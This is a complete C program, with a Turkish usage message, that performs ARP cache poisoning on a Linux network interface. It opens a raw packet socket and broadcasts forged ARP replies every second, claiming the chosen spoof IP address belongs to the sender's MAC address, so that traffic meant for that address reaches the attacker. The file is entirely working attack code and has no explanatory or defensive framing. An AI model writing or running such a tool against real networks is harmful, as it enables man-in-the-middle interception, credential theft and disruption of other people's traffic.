#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <arpa/inet.h>
#include <net/if.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

static volatile int keep_running = 1;

void handle_signal(int sig) {
    keep_running = 0;
}

struct arp_header {
    uint16_t htype;
    uint16_t ptype;
    uint8_t hlen;
    uint8_t plen;
    uint16_t opcode;
    uint8_t sender_mac[6];
    uint8_t sender_ip[4];
    uint8_t target_mac[6];
    uint8_t target_ip[4];
} __attribute__((packed));

int main(int argc, char *argv[]) {
    if (argc != 4) {
        fprintf(stderr, "Kullanim: %s <interface> <target_ip> <spoof_ip>\n", argv[0]);
        return 1;
    }

    const char *iface = argv[1];
    const char *target_ip_str = argv[2];
    const char *spoof_ip_str = argv[3];

    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) {
        perror("socket");
        return 1;
    }

    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);

    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) {
        perror("SIOCGIFINDEX");
        close(sock);
        return 1;
    }
    int ifindex = ifr.ifr_ifindex;

    if (ioctl(sock, SIOCGIFHWADDR, &ifr) < 0) {
        perror("SIOCGIFHWADDR");
        close(sock);
        return 1;
    }

    unsigned char my_mac[6];
    memcpy(my_mac, ifr.ifr_hwaddr.sa_data, 6);

    unsigned char packet[sizeof(struct ethhdr) + sizeof(struct arp_header)];
    memset(packet, 0, sizeof(packet));

    struct ethhdr *eth = (struct ethhdr *)packet;
    memset(eth->h_dest, 0xff, 6);
    memcpy(eth->h_source, my_mac, 6);
    eth->h_proto = htons(ETH_P_ARP);

    struct arp_header *arp = (struct arp_header *)(packet + sizeof(struct ethhdr));
    arp->htype = htons(1);
    arp->ptype = htons(ETH_P_IP);
    arp->hlen = 6;
    arp->plen = 4;
    arp->opcode = htons(2); // ARP Reply

    memcpy(arp->sender_mac, my_mac, 6);
    inet_pton(AF_INET, spoof_ip_str, arp->sender_ip);
    memset(arp->target_mac, 0xff, 6);
    inet_pton(AF_INET, target_ip_str, arp->target_ip);

    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_halen = ETH_ALEN;
    memset(addr.sll_addr, 0xff, 6);

    while (keep_running) {
        sendto(sock, packet, sizeof(packet), 0, (struct sockaddr *)&addr, sizeof(addr));
        sleep(1);
    }

    close(sock);
    return 0;
}
